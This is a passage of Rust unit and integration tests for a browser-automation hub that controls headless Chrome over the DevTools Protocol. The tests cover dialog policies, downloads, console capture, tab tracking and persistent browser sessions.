                .any(|e| matches!(e, HubSideEffect::AutoHandleDialog { .. }))
        );

        st.process_event(
            Some("S1"),
            "Page.javascriptDialogClosed",
            &serde_json::json!({ "result": false }),
        );
        assert!(!st.pending_dialogs.contains_key("T1"));

        // AutoAccept policy: emits AutoHandleDialog(accept = true).
        st.dialog_policy = DialogPolicy::AutoAccept;
        let eff_auto = st.process_event(
            Some("S1"),
            "Page.javascriptDialogOpening",
            &serde_json::json!({
                "type": "prompt",
                "message": "Enter name",
                "defaultPrompt": "Archon",
                "url": "https://example.com"
            }),
        );
        assert!(eff_auto.iter().any(|e| matches!(
            e,
            HubSideEffect::AutoHandleDialog {
                session_id,
                accept: true,
                prompt_text: Some(p)
            } if session_id == "S1" && p == "Archon"
        )));
    }

    #[test]
    fn hub_state_tracks_browser_downloads() {
        let mut st = HubState::new();
        st.process_event(
            None,
            "Browser.downloadWillBegin",
            &serde_json::json!({
                "guid": "dl-1",
                "url": "https://example.com/file.pdf",
                "suggestedFilename": "file.pdf"
            }),
        );
        assert_eq!(st.downloads.get("dl-1").unwrap().state, "inProgress");

        st.process_event(
            None,
            "Browser.downloadProgress",
            &serde_json::json!({
                "guid": "dl-1",
                "state": "completed",
                "receivedBytes": 2048.0,
                "totalBytes": 2048.0
            }),
        );
        let dl = st.downloads.get("dl-1").unwrap();
        assert_eq!(dl.state, "completed");
        assert_eq!(dl.received_bytes, 2048.0);
        assert_eq!(
            st.events
                .iter()
                .filter(|e| e.category == "download")
                .count(),
            2
        );
    }

    #[tokio::test]
    async fn cdp_event_hub_end_to_end() {
        let chrome = find_chrome_binary()
            .expect("Chrome not found. Set CHROME_BIN=/path/to/chrome or install google-chrome.");

        let listener = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
        let port = listener.local_addr().unwrap().port();
        drop(listener);

        let mut chrome_proc = tokio::process::Command::new(&chrome)
            .arg("--headless")
            .arg(format!("--remote-debugging-port={port}"))
            .arg("--no-sandbox")
            .arg("--disable-gpu")
            .arg("--window-size=1280,720")
            .arg("about:blank")
            .stdin(std::process::Stdio::null())
            .stdout(std::process::Stdio::null())
            .stderr(std::process::Stdio::null())
            .spawn()
            .expect("Failed to spawn Chrome");

        let targets_url = format!("http://127.0.0.1:{port}/json");
        let mut ready = false;
        for _ in 0..50 {
            if reqwest::get(&targets_url)
                .await
                .map(|r| r.status().is_success())
                .unwrap_or(false)
            {
                ready = true;
                break;
            }
            sleep(Duration::from_millis(200)).await;
        }
        assert!(ready, "CDP endpoint not ready within 10s");

        let hub = BrowserEventHub::connect(port)
            .await
            .expect("BrowserEventHub::connect failed");
        assert!(hub.is_connected());

        let pages = list_page_targets(port)
            .await
            .expect("list_page_targets failed");
        assert!(!pages.is_empty());
        let first_id = pages[0].id.clone();

        // Connect page session to trigger console output & uncaught exception.
        let session = CdpSession::connect_target(&pages[0])
            .await
            .expect("connect_target failed");
        session
            .goto("data:text/html,<title>Hub Test 1</title><script>console.log('hub-hello'); console.error('hub-boom'); setTimeout(() => { throw new Error('hub-uncaught'); }, 20);</script>")
            .await
            .expect("goto failed");

        // Give events a moment to stream in.
        sleep(Duration::from_millis(250)).await;

        let console_entries = hub.query_console(Some(&first_id), None, None, 50);
        assert!(
            console_entries
                .iter()
                .any(|c| c.message.contains("hub-hello")),
            "expected console.log in {console_entries:?}"
        );
        assert!(
            console_entries
                .iter()
                .any(|c| c.level == "error" && c.message.contains("hub-boom")),
            "expected console.error in {console_entries:?}"
        );
        assert!(
            console_entries
                .iter()
                .any(|c| c.level == "exception" && c.message.contains("hub-uncaught")),
            "expected uncaught exception in {console_entries:?}"
        );

        // wait_for_idle should settle promptly on a quiet page.
        let idle = hub
            .wait_for_idle(
                &first_id,
                Duration::from_millis(150),
                Duration::from_secs(3),
            )
            .await;
        assert!(idle.settled, "expected page to settle: {idle:?}");
        assert_eq!(idle.remaining_in_flight, 0);

        // Open a second tab via browser-level CDP and verify automatic target discovery.
        let created = hub
            .send_cmd(
                None,
                "Target.createTarget",
                serde_json::json!({ "url": "data:text/html,<title>Hub Test 2</title><h1>Tab Two</h1>" }),
            )
            .await
            .expect("Target.createTarget failed");
        let second_id = created["targetId"]
            .as_str()
            .expect("targetId in createTarget")
            .to_string();

        sleep(Duration::from_millis(300)).await;

        let pages2 = list_page_targets(port).await.expect("list_page_targets 2");
        assert!(pages2.iter().any(|p| p.id == second_id));

        // Activate second tab and ensure hub tracks it.
        hub.send_cmd(
            None,
            "Target.activateTarget",
            serde_json::json!({ "targetId": second_id }),
        )
        .await
        .expect("Target.activateTarget failed");
        sleep(Duration::from_millis(250)).await;

        let resolved = hub
            .resolve_active_target(&pages2, None)
            .await
            .expect("resolve_active_target failed");
        assert_eq!(
            resolved.id, second_id,
            "hub should follow activated second tab"
        );

        // Trigger a JS alert() on the second tab (non-blocking via setTimeout) and handle it via the hub.
        let session2 = CdpSession::connect_target(resolved)
            .await
            .expect("connect_target 2");
        let _ = session2
            .evaluate("setTimeout(() => alert('hello-dialog'), 10); 'scheduled'")
            .await
            .expect("schedule alert failed");

        let mut saw_dialog = false;
        for _ in 0..20 {
            if hub.has_pending_dialog(&second_id) {
                saw_dialog = true;
                break;
            }
            sleep(Duration::from_millis(50)).await;
        }
        assert!(
            saw_dialog,
            "hub should have detected opening JS alert dialog"
        );

        let handled = hub
            .handle_dialog(Some(&second_id), true, None)
            .await
            .expect("handle_dialog failed");
        assert!(handled.contains("Accepted alert dialog"), "got: {handled}");
        assert!(!hub.has_pending_dialog(&second_id));

        // Auto-accept policy handles a confirm() dialog automatically.
        hub.set_dialog_policy(DialogPolicy::AutoAccept);
        let confirm_val = session2
            .evaluate("confirm('auto-ok?')")
            .await
            .expect("auto-accepted confirm should not hang");
        assert_eq!(confirm_val, serde_json::json!(true));

        hub.close();
        assert!(!hub.is_connected());
        chrome_proc.kill().await.ok();
        chrome_proc.wait().await.ok();
    }

    #[test]
    fn browser_action_open_deserializes_and_is_default() {
        let args: BrowserArgs = serde_json::from_str(r#"{"action":"open"}"#).unwrap();
        assert!(matches!(args.action, BrowserAction::Open));
        assert!(Tool::SUBACTIONS.contains(&"open"));
        assert_eq!(Tool::DEFAULT_ACTION, Some("open"));
        assert_eq!(
            Tool::header_label(&serde_json::json!({"action": "open"})).as_deref(),
            Some("open")
        );
    }

    #[test]
    fn browser_action_quit_deserializes_and_is_exposed() {
        let args: BrowserArgs = serde_json::from_str(r#"{"action":"quit"}"#).unwrap();
        assert!(matches!(args.action, BrowserAction::Quit));
        assert!(Tool::SUBACTIONS.contains(&"close"));
        assert!(Tool::SUBACTIONS.contains(&"quit"));
        assert_eq!(
            Tool::header_label(&serde_json::json!({"action": "quit"})).as_deref(),
            Some("quit")
        );
    }

    #[test]
    fn build_systemd_scope_args_formats_unit_and_forwards_chrome_args() {
        let chrome_args = vec![
            "--remote-debugging-port=9222".to_string(),
            "--user-data-dir=/tmp/profile".to_string(),
            "about:blank".to_string(),
        ];
        let (unit, args) = super::registry::build_systemd_scope_args(
            9222,
            std::path::Path::new("/usr/bin/google-chrome-stable"),
            &chrome_args,
        );
        assert_eq!(unit, "archon-browser-9222.scope");
        assert!(args.contains(&"--user".to_string()));
        assert!(args.contains(&"--scope".to_string()));
        assert!(args.contains(&"--collect".to_string()));
        assert!(args.contains(&"--unit=archon-browser-9222".to_string()));
        let sep_pos = args.iter().position(|a| a == "--").unwrap();
        assert_eq!(args[sep_pos + 1], "/usr/bin/google-chrome-stable");
        assert_eq!(&args[sep_pos + 2..], chrome_args.as_slice());
    }

    #[test]
    fn launch_meta_status_label_formats_systemd_and_setsid() {
        let sd = super::registry::BrowserLaunchMeta {
            pid: 4242,
            port: 9222,
            profile_dir: "/tmp/p".into(),
            launch_mode: "systemd-scope".into(),
            systemd_unit: Some("archon-browser-9222.scope".into()),
            started_at_ms: 0,
        };
        assert_eq!(
            sd.status_label(),
            "CDP (persistent, archon-browser-9222.scope, pid 4242)"
        );

        let fallback = super::registry::BrowserLaunchMeta {
            pid: 9999,
            port: 9222,
            profile_dir: "/tmp/p".into(),
            launch_mode: "setsid".into(),
            systemd_unit: None,
            started_at_ms: 0,
        };
        assert_eq!(
            fallback.status_label(),
            "CDP (persistent, setsid, pid 9999)"
        );
    }

    #[test]
    fn hub_state_cleans_up_script_ids_on_destroy_and_detach() {
        let mut st = HubState::new();
        st.target_to_session.insert("t1".into(), "s1".into());
        st.session_to_target.insert("s1".into(), "t1".into());
        st.script_ids.insert("s1".into(), "script-1".into());

        st.process_event(
            None,
            "Target.targetDestroyed",
            &serde_json::json!({ "targetId": "t1" }),
        );
        assert!(!st.script_ids.contains_key("s1"));

        st.target_to_session.insert("t2".into(), "s2".into());
        st.session_to_target.insert("s2".into(), "t2".into());
        st.script_ids.insert("s2".into(), "script-2".into());

        st.process_event(
            None,
            "Target.detachedFromTarget",
            &serde_json::json!({ "sessionId": "s2" }),
        );
        assert!(!st.script_ids.contains_key("s2"));
    }

    #[tokio::test]
    async fn registry_close_and_quit_when_idle_are_graceful() {
        let reg = BrowserRegistry::new_for_test();
        let close_msg = reg.close().await.unwrap();
        assert!(
            close_msg.contains("No active browser session"),
            "{close_msg}"
        );

        // Bind and immediately drop a TCP listener to pick an unused local port.
        let listener = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
        let unused_port = listener.local_addr().unwrap().port();
        drop(listener);

        let quit_msg = reg.quit(unused_port).await.unwrap();
        assert!(quit_msg.contains("No running browser found"), "{quit_msg}");
    }

    /// Live end-to-end persistence test: launches a real persistent Chrome,
    /// verifies `close()` and `shutdown()` leave it running so a second
    /// registry (simulating another Archon session) can connect to it, then
    /// shuts it down cleanly via `quit(port)`.
    #[tokio::test]
    #[ignore = "spawns a real Chrome browser window"]
    async fn persistent_chrome_survives_detach_and_shutdown_until_quit() {
        let listener = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
        let port = listener.local_addr().unwrap().port();
        drop(listener);

        let profile = tempfile::tempdir().unwrap();
        let profile_str = profile.path().to_string_lossy().into_owned();

        // Session 1 launches persistent Chrome.
        let reg1 = BrowserRegistry::new_for_test();
        let s1 = reg1
            .get_or_init(port, &profile_str, true, None)
            .await
            .expect("session 1 should launch persistent Chrome");
        s1.goto("data:text/html,<title>PersistentTest</title><p>alive</p>")
            .await
            .expect("goto failed");

        // Detaching (close) and simulating Archon exit (shutdown) must NOT kill Chrome.
        let detach_msg = reg1.close().await.expect("close failed");
        assert!(detach_msg.contains("Chrome left running"), "{detach_msg}");
        reg1.shutdown().await;
        assert!(
            BrowserRegistry::cdp_reachable(port).await,
            "persistent Chrome should remain reachable after detach/shutdown"
        );

        // Session 2 (independent registry) attaches to the existing Chrome and sees the tab.
        let reg2 = BrowserRegistry::new_for_test();
        let s2 = reg2
            .get_or_init(port, &profile_str, true, None)
            .await
            .expect("session 2 should attach to persistent Chrome");
        assert_eq!(s2.title().await.unwrap(), "PersistentTest");

        // Explicit `quit` shuts Chrome down cleanly via CDP `Browser.close`.
        let quit_msg = reg2.quit(port).await.expect("quit failed");
        assert!(quit_msg.contains("shut down cleanly"), "{quit_msg}");
        assert!(
            !BrowserRegistry::cdp_reachable(port).await,
            "Chrome should no longer be reachable after quit"
        );
    }
}
